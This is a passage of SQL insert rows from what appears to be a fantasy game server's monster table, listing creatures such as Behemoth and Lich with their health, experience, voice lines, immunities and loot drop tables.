(12942, 0, 'Behemoth', 0, 45000, 45000, 150, 1, '[\"You\'re so little!\",\"Human flesh - delicious!\",\"Crush the intruders!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"5893\",\"count\":\"1\",\"chance\":\"1200\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12943, 0, 'Stonecracker', 0, 160000, 320000, 115, 1, '[\"HUAHAHA!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2157\",\"count\":\"2\",\"chance\":\"30000\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"11111\"},{\"id\":\"5930\",\"count\":\"1\",\"chance\":\"100000\"},{\"id\":\"40407\",\"count\":\"3\",\"chance\":\"8000\"},{\"id\":\"7385\",\"count\":\"1\",\"chance\":\"2300\"},{\"id\":\"15546\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"2385\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"11241\",\"count\":\"1\",\"chance\":\"8000\"},{\"id\":\"41060;36510;41298;41294;42139;41272\",\"count\":\"1\",\"chance\":\"7000\"}]', NULL),
(12944, 0, 'Midnight Panther', 0, 40875, 38500, 150, 1, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"4500\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12945, 0, 'Draken Elite', 0, 40875, 36000, 150, 0, '[\"For ze emperor!\"]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12946, 0, 'Paiz The Pauperizer', 0, 110000, 230000, 115, 0, '[\"Hizzzzzz!\",\"For ze emperor!\",\"You will die zhouzandz deazhz!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2157\",\"count\":\"2\",\"chance\":\"30000\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"11111\"},{\"id\":\"12614\",\"count\":\"1\",\"chance\":\"100000\"},{\"id\":\"40407\",\"count\":\"3\",\"chance\":\"8000\"},{\"id\":\"15546;5015\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"11241\",\"count\":\"1\",\"chance\":\"8000\"},{\"id\":\"41060;36510;41298;41294;42139;41272\",\"count\":\"1\",\"chance\":\"7000\"}]', NULL),
(12947, 0, 'Ghastly Dragon', 0, 40000, 33500, 95, 1, '[\"EMBRACE MY GIFTS!\",\"I WILL FEAST ON YOUR SOUL!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11366\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12948, 0, 'Ethershreck', 0, 120000, 300000, 140, 1, '[\"I WILL FEAST ON YOUR SOUL!\"]', '[\"paralyze\",\"invisible\",\"death\",\"earth\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[]', NULL),
(12949, 0, 'Grim Reaper', 0, 52000, 80000, 90, 0, '[\"Death!\",\"Come a little closer!\",\"The end is near!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"6500\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12950, 0, 'Heartless', 0, 250000, 450000, 115, 1, '[\"Death!\",\"Come a little closer!\",\"The end is near!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2157\",\"count\":\"6\",\"chance\":\"30000\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"11111\"},{\"id\":\"12434\",\"count\":\"1\",\"chance\":\"100000\"},{\"id\":\"40407\",\"count\":\"3\",\"chance\":\"8000\"},{\"id\":\"7385\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"15546\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"11241\",\"count\":\"1\",\"chance\":\"8000\"},{\"id\":\"41060;36510;41298;41294;42139;41272\",\"count\":\"1\",\"chance\":\"7000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10000\"}]', NULL),
(12951, 0, 'Lizard Chosen', 0, 48000, 51000, 90, 0, '[\"Grzzzzzzz!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"15\",\"chance\":\"65000\"},{\"id\":\"11326\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12952, 0, 'Flamebound Fiend', 0, 500000, 3500000, 215, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"100000\"},{\"id\":\"9931;12607\",\"count\":\"1\",\"chance\":\"100000\"},{\"id\":\"29005\",\"count\":\"1\",\"chance\":\"10000\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"41197;15434;25523;41046;8926;2131;7410;40351;41044;41045;6433;10554;15407;13559;22397;22396;28999;46139;46137;46137\",\"count\":\"1\",\"chance\":\"100000\"}]', NULL),
(12953, 0, 'Glooth Bomb', 0, 2000000, 18000000, 280, 0, '[]', '[\"invisible\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12954, 0, 'Undead Dragon', 0, 42000, 38000, 100, 0, '[\"FEEEED MY ETERNAL HUNGER!\",\"I SENSE LIFE\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"11233\",\"count\":1,\"chance\":\"5000\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12955, 0, 'Dracola', 0, 165000, 350000, 95, 0, '[\"DEATH CAN\'T STOP MY HUNGER!\"]', '[\"paralyze\",\"invisible\",\"drown\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[]', NULL),
(12956, 0, 'Draptor', 0, 42000, 45000, 90, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"13294\",\"count\":\"1\",\"chance\":\"100\"}]', NULL),
(12957, 0, 'Spidris', 0, 87000, 100000, 55, 1, '[\"Eeeeeeyyyyh!\",\"Iiiiieeeeeh!\"]', '[\"earth\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12958, 0, 'Crimson Tormentor', 0, 700000, 7000000, 215, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"100000\"},{\"id\":\"9931;12607\",\"count\":\"1\",\"chance\":\"100000\"},{\"id\":\"27629\",\"count\":\"1\",\"chance\":\"25000\"},{\"id\":\"2148\",\"count\":\"69\",\"chance\":\"40500\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"41197;15434;25523;41046;8926;2131;7410;40351;6433;15407;10554;25413;13298;40949;9955;25380;41048;13559;41241;22726;22397;22396;28999;46139;46137;42183\",\"count\":\"1\",\"chance\":\"100000\"}]', NULL),
(12959, 0, 'Spitter', 0, 85000, 95000, 55, 1, '[]', '[\"earth\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"15486\",\"count\":\"1\",\"chance\":\"2000\"}]', NULL),
(12960, 0, 'Waspoid', 0, 82000, 90000, 65, 0, '[\"Peeex!\"]', '[\"earth\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"15483\",\"count\":\"1\",\"chance\":\"2500\"}]', NULL),
(12961, 0, 'Lady bug', 0, 82000, 90000, 216, 0, '[\"Nee pah!\"]', '[\"earth\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"5741;2645\",\"count\":\"1\",\"chance\":\"6200\"},{\"id\":\"11302;11301;11304;11303\",\"count\":\"1\",\"chance\":\"6000\"},{\"id\":\"8891;9931;11356\",\"count\":\"1\",\"chance\":\"6000\"},{\"id\":\"2522;2520;11117\",\"count\":\"1\",\"chance\":\"7020\"},{\"id\":\"8889;8887;12607;8880\",\"count\":\"1\",\"chance\":\"4800\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12962, 0, 'Crawler', 0, 85000, 97000, 65, 1, '[\"Sssschrchrsss!\"]', '[\"earth\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"15482\",\"count\":\"1\",\"chance\":\"3000\"}]', NULL),
(12963, 0, 'Frost Maiden', 0, 52000, 58000, 80, 0, '[\"So you think you are cool?\",\"I hope it is not too cold for you! HeHeHe.\",\"Freeze!\"]', '[\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"4\",\"chance\":\"3500\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12964, 0, 'Ice Golem', 0, 55000, 62000, 65, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"100\",\"chance\":\"36450\"},{\"id\":\"2148\",\"count\":\"100\",\"chance\":\"36450\"},{\"id\":\"2148\",\"count\":\"32\",\"chance\":\"36450\"},{\"id\":\"2152\",\"count\":\"5\",\"chance\":\"2450\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12965, 0, 'Tundra Troll', 0, 60000, 75000, 90, 0, '[\"Hmm Humansoup\",\"Stand still ya tasy snack!\",\"Joh Thun!\",\"Brore Smode!\",\"Horre Sjan Flan!\",\"Forle Bramma!\"]', '[\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"100\",\"chance\":\"36450\"},{\"id\":\"2148\",\"count\":\"100\",\"chance\":\"36450\"},{\"id\":\"2148\",\"count\":\"32\",\"chance\":\"36450\"},{\"id\":\"2152\",\"count\":\"5\",\"chance\":\"2450\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12966, 0, 'Golden Lord', 0, 75000, 105000, 105, 0, '[\"MINE!\",\"No prisoners!\",\"You\'re no match for me!\"]', '[\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12967, 0, 'Actors Power', 0, 500000, 2500000, 215, 0, '[\"Its not your time yet!\",\"Go back, Intruder!\"]', '[\"lifedrain\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[]', NULL),
(12968, 0, 'Lich', 0, 80000, 95000, 105, 0, '[\"Doomed be the living!\",\"Death awaits all!\",\"Thy living flesh offends me!\",\"Death and Decay!\",\"You will endure agony beyond thy death!\",\"Pain sweet pain!\",\"Come to me my children!\"]', '[\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"2178\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12969, 0, 'Bonebeast', 0, 10210, 20000, 40, 0, '[\"Cccchhhhhhhhh!\",\"Knooorrrrr!\"]', '[\"death\",\"earth\",\"drown\",\"lifedrain\",\"paralyze\",\"invisible\",\"drunk\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[]', NULL),
(12970, 0, 'Hellfire Fighter', 0, 92000, 130000, 100, 0, '[]', '[\"fire\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"10553\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12971, 0, 'Inferno Blob', 0, 400000, 800000, 115, 1, '[\"Death!\",\"Come a little closer!\",\"The end is near!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2157\",\"count\":\"6\",\"chance\":\"30000\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"11111\"},{\"id\":\"40407\",\"count\":\"3\",\"chance\":\"8000\"},{\"id\":\"7385\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"15546\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"43543\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"22397;22396;28999;46139;46137;42183\",\"count\":\"1\",\"chance\":\"5000\"},{\"id\":\"11241\",\"count\":\"1\",\"chance\":\"8000\"},{\"id\":\"41060;36510;41298;41294;42139;41272\",\"count\":\"1\",\"chance\":\"7000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10000\"}]', NULL),
(12972, 0, 'Humongous Fungus', 0, 104000, 120000, 85, 0, '[\"Munch munch munch!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"100\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"38759\",\"count\":\"1\",\"chance\":\"1200\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12973, 0, 'Humorless Fungus', 305, 99000, 102000, 50, 0, '[\"Munch munch munch!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"100\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"38759\",\"count\":\"1\",\"chance\":\"1200\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12974, 0, 'Hideous Fungus', 0, 110000, 175000, 90, 0, '[\"Munch munch munch!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"38759\",\"count\":\"1\",\"chance\":\"1200\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12975, 0, 'Ancient Fungus', 0, 700000, 5000000, 115, 0, '[\"Munch munch munch!\"]', '[\"earth\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12976, 0, 'Dawn Strayer', 0, 104000, 110000, 85, 0, '[]', '[\"drown\",\"lifedrain\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"100\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"41310\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"44329\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12977, 0, 'Captain Bloodbeard', 0, 165000, 250000, 125, 1, '[\"Give up!\",\"Hiyaa\",\"Plundeeeeer!\"]', '[\"drown\",\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"6097;6102;6098;6099;6100\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"21399\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
